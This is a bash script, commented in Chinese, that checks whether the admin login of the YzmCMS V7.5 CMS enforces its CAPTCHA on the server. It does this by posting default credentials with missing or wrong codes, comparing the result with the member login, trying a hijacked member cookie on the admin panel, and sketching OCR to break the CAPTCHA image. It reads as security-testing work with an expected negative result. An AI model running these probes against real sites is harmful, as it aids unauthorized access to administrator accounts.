#!/usr/bin/env bash
# YzmCMS V7.5：后台登录验证码是否被服务端真校验 —— 对照实验脚本
# 用法: ./yzmcms-admin-captcha-enforced.sh http://TARGET [已接管会员cookie串]
# 结论口径: 后台无论带不带 code 都回「验证码不正确！」 => 校验正常（阴性，非漏洞）
set -u
B="${1:?usage: $0 http://TARGET [member_cookie]}"
MC="${2:-}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

echo "=== [1] 后台登录入口是否可达/独立 ==="
curl -s -A "$UA" -c aj.txt "$B/admin/index/login.html" -o admin_login.html
wc -c admin_login.html
grep -oE '<title>[^<]*' admin_login.html
grep -oE 'src="[^"]*api/index/code\.html[^"]*"' admin_login.html

echo "=== [2] 后台：不带 code / code=abcd / code=0000 ==="
for c in NONE abcd 0000; do
  if [ "$c" = NONE ]; then D='username=admin&password=123456&dosubmit=1';
  else D="username=admin&password=123456&code=$c&dosubmit=1"; fi
  printf 'code=%s -> ' "$c"
  curl -s -A "$UA" -b aj.txt -X POST --data "$D" "$B/admin/index/login.html"; echo
done
# 期望: 全部 {"status":0,"message":"验证码不正确！"}  => 服务端强制校验
# 若出现 {"status":0,"message":"用户名或密码错误！"} => 后台也漏校验，转 id=642 打法

echo "=== [3] 强对照：前台会员登录不带 code ==="
curl -s -A "$UA" -c mj.txt "$B/member/index/login.html" -o /dev/null
curl -s -A "$UA" -b mj.txt -X POST --data 'username=admin&password=x' "$B/member/index/login.html"; echo
# 期望: {"status":0,"message":"用户名或密码错误！"}（进入凭据比对）

echo "=== [4] 会员会话横向进后台 ==="
if [ -n "$MC" ]; then
  curl -s -A "$UA" -b "$MC" -w ' [%{http_code} %{size_download}B]\n' "$B/admin/index/init.html"
  # 期望: 200 但 ~187B 空壳 => 会员会话不被后台接受
else
  echo "(skip: 未传会员 cookie)"
fi

echo "=== [5] 后台验证码图（供 OCR 可行性评估） ==="
curl -s -A "$UA" -b aj.txt "$B/api/index/code.html" -o code.png
file code.png
# convert code.png -resize 400% -colorspace Gray -threshold 50% code_big.png
# tesseract code_big.png stdout --psm 7 -c tessedit_char_whitelist=0123456789abcdefghijklmnopqrstuvwxyz